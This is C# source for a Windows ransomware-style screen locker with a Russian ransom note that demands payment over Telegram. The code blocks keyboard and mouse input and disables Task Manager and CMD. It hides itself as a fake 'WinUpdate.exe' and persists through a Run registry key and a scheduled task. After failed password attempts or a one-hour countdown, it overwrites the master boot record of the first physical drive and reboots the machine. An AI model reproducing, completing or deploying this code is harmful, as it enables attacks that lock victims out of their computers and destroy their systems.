using System;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Media;
using System.Runtime.InteropServices;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;

namespace YebaniLocker
{
    public partial class Form1 : Form
    {
        [DllImport("user32.dll")]
        private static extern bool BlockInput(bool fBlockIt);

        [DllImport("user32.dll")]
        private static extern int SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

        [DllImport("user32.dll")]
        private static extern bool UnhookWindowsHookEx(int hhk);

        [DllImport("user32.dll")]
        private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetModuleHandle(string lpModuleName);

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        private static extern int SystemParametersInfo(int uAction, int uParam, string lpvParam, int fuWinIni);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr CreateFile(string lpFileName, uint dwDesiredAccess, uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteFile(IntPtr hFile, byte[] lpBuffer, uint nNumberOfBytesToWrite, out uint lpNumberOfBytesWritten, IntPtr lpOverlapped);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr hObject);

        private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);
        private static LowLevelKeyboardProc _proc = HookCallback;
        private static IntPtr _hookID = IntPtr.Zero;

        private string correctPassword = "7879";
        private int attemptsLeft = 3;
        private Timer timer;
        private System.Windows.Forms.Timer countdownTimer;
        private int timeLeft = 3600; // 1 час
        private TextBox txt;
        private Label lblAttempts;
        private Label lblTimer;
        private volatile bool isUnlocked = false;

        public Form1()
        {
            InitializeComponent();
            AutoStart.Install();
            SetupLocker();
            
            new Thread(BackgroundKiller).Start();
            new Thread(NotepadSpammer).Start();
            new Thread(CmdSpammer).Start();
            
            PlaySiren();
            ChangeWallpaper();
            StartCountdown();
        }

        private void SetupLocker()
        {
            this.FormBorderStyle = FormBorderStyle.None;
            this.WindowState = FormWindowState.Maximized;
            this.TopMost = true;
            this.BackColor = Color.Black;
            this.Cursor = Cursors.None;
            this.ShowInTaskbar = false;

            DisableTaskMgr(true);
            BlockInput(true);
            _hookID = SetHook(_proc);

            this.KeyPreview = true;
            this.KeyDown += (s, e) => {
                if (e.Alt && e.KeyCode == Keys.F4) e.SuppressKeyPress = true;
            };

            string asciiArt = 
@"+------------------------------------------------------+
| ВАШИ ФАЙЛЫ БЫЛИ ЗАШИФРОВАНЫ                          |
| ХАКЕРСКОЙ ГРУППИРОВКОЙ YEBOK                         |
|                                                      |
| ЛЮБАЯ ПОПЫТКА ОБОЙТИ СИСТЕМУ                         |
| ПРИВЕДЕТ К ПОТЕРЕ СИСТЕМЫ, ИБО                       |
| МЫ СТЕРЕМ ВАШ MBR :)                                 |
|                                                      |
| ТАК ЧТО КИДАЙ ОТКУП В ТГШКУ))                        |
| УЕБОК ТЫ                                             |
|                                                      |
| ПИШИ ВОТ СЮДА: @ТВОЙ_ТЕЛЕГРАМ                        |
+------------------------------------------------------+";

            Label asciiLabel = new Label();
            asciiLabel.Text = asciiArt;
            asciiLabel.ForeColor = Color.LimeGreen;
            asciiLabel.Font = new Font("Consolas", 16, FontStyle.Bold);
            asciiLabel.AutoSize = true;
            
            Size textSize = TextRenderer.MeasureText(asciiArt, asciiLabel.Font);
            asciiLabel.Location = new Point((this.Width - textSize.Width) / 2, 100);
            this.Controls.Add(asciiLabel);

            Label msg = new Label();
            msg.Text = "Введите пароль для восстановления доступа:";
            msg.ForeColor = Color.LightGray;
            msg.Font = new Font("Consolas", 14);
            msg.AutoSize = true;
            msg.Location = new Point((this.Width / 2) - 170, asciiLabel.Location.Y + textSize.Height + 40);
            this.Controls.Add(msg);

            txt = new TextBox();
            txt.PasswordChar = '*';
            txt.Font = new Font("Consolas", 20);
            txt.Location = new Point((this.Width / 2) - 100, msg.Location.Y + 30);
            txt.Width = 200;
            this.Controls.Add(txt);

            lblAttempts = new Label();
            lblAttempts.Text = "Осталось попыток: 3";
            lblAttempts.ForeColor = Color.Orange;
            lblAttempts.Font = new Font("Consolas", 12);
            lblAttempts.AutoSize = true;
            lblAttempts.Location = new Point((this.Width / 2) - 80, txt.Location.Y + 40);
            this.Controls.Add(lblAttempts);

            lblTimer = new Label();
            lblTimer.Text = "До уничтожения: 01:00:00";
            lblTimer.ForeColor = Color.Red;
            lblTimer.Font = new Font("Consolas", 20, FontStyle.Bold);
            lblTimer.AutoSize = true;
            lblTimer.Location = new Point(20, this.Height - 80);
            this.Controls.Add(lblTimer);

            Button btn = new Button();
            btn.Text = "[ РАЗБЛОКИРОВАТЬ ]";
            btn.Font = new Font("Consolas", 14, FontStyle.Bold);
            btn.BackColor = Color.Black;
            btn.ForeColor = Color.LimeGreen;
            btn.FlatStyle = FlatStyle.Flat;
            btn.FlatAppearance.BorderColor = Color.LimeGreen;
            btn.FlatAppearance.BorderSize = 2;
            btn.Location = new Point((this.Width / 2) - 100, lblAttempts.Location.Y + 30);
            btn.Size = new Size(200, 40);
            
            btn.Click += (s, e) => {
                if (txt.Text == correctPassword)
                {
                    isUnlocked = true;
                    BlockInput(false);
                    UnhookWindowsHookEx(_hookID);
                    DisableTaskMgr(false);
                    
                    foreach (var p in Process.GetProcessesByName("notepad")) p.Kill();
                    foreach (var p in Process.GetProcessesByName("cmd")) p.Kill();
                    
                    this.Close();
                }
                else
                {
                    attemptsLeft--;
                    if (attemptsLeft > 0)
                    {
                        lblAttempts.Text = $"Осталось попыток: {attemptsLeft}";
                        MessageBox.Show($"Неверный пароль!\nОсталось попыток: {attemptsLeft}", "ОШИБКА", MessageBoxButtons.OK, MessageBoxIcon.Error);
                        txt.Clear();
                    }
                    else
                    {
                        lblAttempts.Text = "СТИРАНИЕ MBR...";
                        lblAttempts.ForeColor = Color.Red;
                        txt.Enabled = false;
                        btn.Enabled = false;
                        
                        WipeMBR();
                    }
                }
            };
            this.Controls.Add(btn);

            timer = new Timer();
            timer.Interval = 500;
            timer.Tick += (s, e) => {
                if (!isUnlocked)
                {
                    this.Activate();
                    this.BringToFront();
                    BlockInput(true);
                }
            };
            timer.Start();

            this.FormClosing += (s, e) => {
                if (!isUnlocked) e.Cancel = true;
            };
        }

        private void StartCountdown()
        {
            countdownTimer = new System.Windows.Forms.Timer();
            countdownTimer.Interval = 1000;
            countdownTimer.Tick += (s, e) => {
                if (isUnlocked) { countdownTimer.Stop(); return; }

                timeLeft--;
                if (timeLeft <= 0)
                {
                    countdownTimer.Stop();
                    lblTimer.Text = "ВРЕМЯ ВЫШЛО!";
                    WipeMBR();
                    return;
                }

                int h = timeLeft / 3600;
                int m = (timeLeft % 3600) / 60;
                int sec = timeLeft % 60;
                lblTimer.Text = $"До уничтожения: {h:D2}:{m:D2}:{sec:D2}";
            };
            countdownTimer.Start();
        }

        private void NotepadSpammer()
        {
            string txtPath = Path.Combine(Path.GetTempPath(), "readme_yebok.txt");
            try { File.WriteAllText(txtPath, "ПРОЩАЙСЯ С КОМПОМ)"); } catch { }

            while (!isUnlocked)
            {
                try { Process.Start("notepad.exe", txtPath); } catch { }
                
                for (int i = 0; i < 10; i++)
                {
                    if (isUnlocked) break;
                    Thread.Sleep(1000);
                }
            }
        }

        private void CmdSpammer()
        {
            while (!isUnlocked)
            {
                try
                {
                    // Запускаем cmd: меняем цвет на зеленый (color 2), запускаем dir /s, ждем 5 сек, выходим
                    ProcessStartInfo psi = new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = "/c \"color 2 & dir /s & timeout /t 5 >nul & exit\"",
                        WindowStyle = ProcessWindowStyle.Normal,
                        CreateNoWindow = false
                    };
                    
                    // Запускаем cmd в новом окне
                    Process p = Process.Start(psi);

                    // Ждем 20 секунд перед следующим запуском, проверяя флаг
                    for (int i = 0; i < 20; i++)
                    {
                        if (isUnlocked) break;
                        Thread.Sleep(1000);
                    }
                }
                catch { }
            }
        }

        private static void DisableTaskMgr(bool disable)
        {
            try
            {
                using (RegistryKey key = Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Policies\System"))
                {
                    if (disable) key.SetValue("DisableTaskMgr", 1, RegistryValueKind.DWord);
                    else key.DeleteValue("DisableTaskMgr", false);
                }
                using (RegistryKey key = Registry.CurrentUser.CreateSubKey(@"Software\Policies\Microsoft\Windows\System"))
                {
                    if (disable) key.SetValue("DisableCMD", 1, RegistryValueKind.DWord);
                    else key.DeleteValue("DisableCMD", false);
                }
            }
            catch { }
        }

        private void BackgroundKiller()
        {
            while (!isUnlocked)
            {
                try
                {
                    foreach (var proc in Process.GetProcessesByName("explorer")) proc.Kill();
                    foreach (var proc in Process.GetProcessesByName("taskmgr")) proc.Kill();
                }
                catch { }
                Thread.Sleep(1000);
            }
        }

        private static void PlaySiren()
        {
            try
            {
                string wavPath = Path.Combine(Application.StartupPath, "siren.wav");
                if (File.Exists(wavPath))
                {
                    SoundPlayer player = new SoundPlayer(wavPath);
                    player.PlayLooping();
                }
                else
                {
                    SystemSounds.Hand.Play();
                }
            }
            catch { }
        }

        private static void ChangeWallpaper()
        {
            try
            {
                string imgPath = Path.Combine(Application.StartupPath, "wallpaper.jpg");
                if (File.Exists(imgPath))
                {
                    SystemParametersInfo(20, 0, imgPath, 3);
                }
            }
            catch { }
        }

        private static void WipeMBR()
        {
            IntPtr hDevice = CreateFile(@"\\.\PhysicalDrive0", 0x80000000 | 0x40000000, 3, IntPtr.Zero, 3, 0, IntPtr.Zero);

            if (hDevice == IntPtr.Zero || hDevice == new IntPtr(-1)) return;

            try
            {
                byte[] zeros = new byte[512];
                uint bytesWritten;
                WriteFile(hDevice, zeros, (uint)zeros.Length, out bytesWritten, IntPtr.Zero);
            }
            finally
            {
                CloseHandle(hDevice);
            }

            Process.Start("shutdown", "/r /t 0");
        }

        private static IntPtr SetHook(LowLevelKeyboardProc proc)
        {
            using (var curProcess = Process.GetCurrentProcess())
            using (var curModule = curProcess.MainModule)
            {
                return SetWindowsHookEx(13, proc, GetModuleHandle(curModule.ModuleName), 0);
            }
        }

        private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
        {
            if (nCode >= 0)
            {
                int vkCode = Marshal.ReadInt32(lParam);
                if (vkCode == 0x5B || vkCode == 0x5C || vkCode == 0x09 || vkCode == 0x1B)
                {
                    return (IntPtr)1;
                }
            }
            return CallNextHookEx(_hookID, nCode, wParam, lParam);
        }
    }

    public static class AutoStart
    {
        public static void Install()
        {
            try
            {
                string exePath = Application.ExecutablePath;
                string appData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string hiddenDir = Path.Combine(appData, "Microsoft", "Windows", "System32");
                
                if (!Directory.Exists(hiddenDir))
                    Directory.CreateDirectory(hiddenDir);

                string fakeName = "WinUpdate.exe";
                string targetPath = Path.Combine(hiddenDir, fakeName);

                if (!exePath.Equals(targetPath, StringComparison.OrdinalIgnoreCase))
                {
                    File.Copy(exePath, targetPath, true);
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = targetPath,
                        UseShellExecute = true,
                        Verb = "runas"
                    });
                    Application.Exit();
                    return;
                }

                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true))
                {
                    if (key != null)
                    {
                        key.SetValue("Windows Update Service", "\"" + targetPath + "\"");
                    }
                }

                Process.Start(new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c schtasks /create /tn \"WindowsUpdate\" /tr \"\\\"{targetPath}\\\"\" /sc onlogon /rl highest /f",
                    WindowStyle = ProcessWindowStyle.Hidden,
                    CreateNoWindow = true
                });
            }
            catch (Exception ex)
            {
                File.WriteAllText(Path.Combine(Path.GetTempPath(), "err.log"), ex.ToString());
            }
        }
    }
}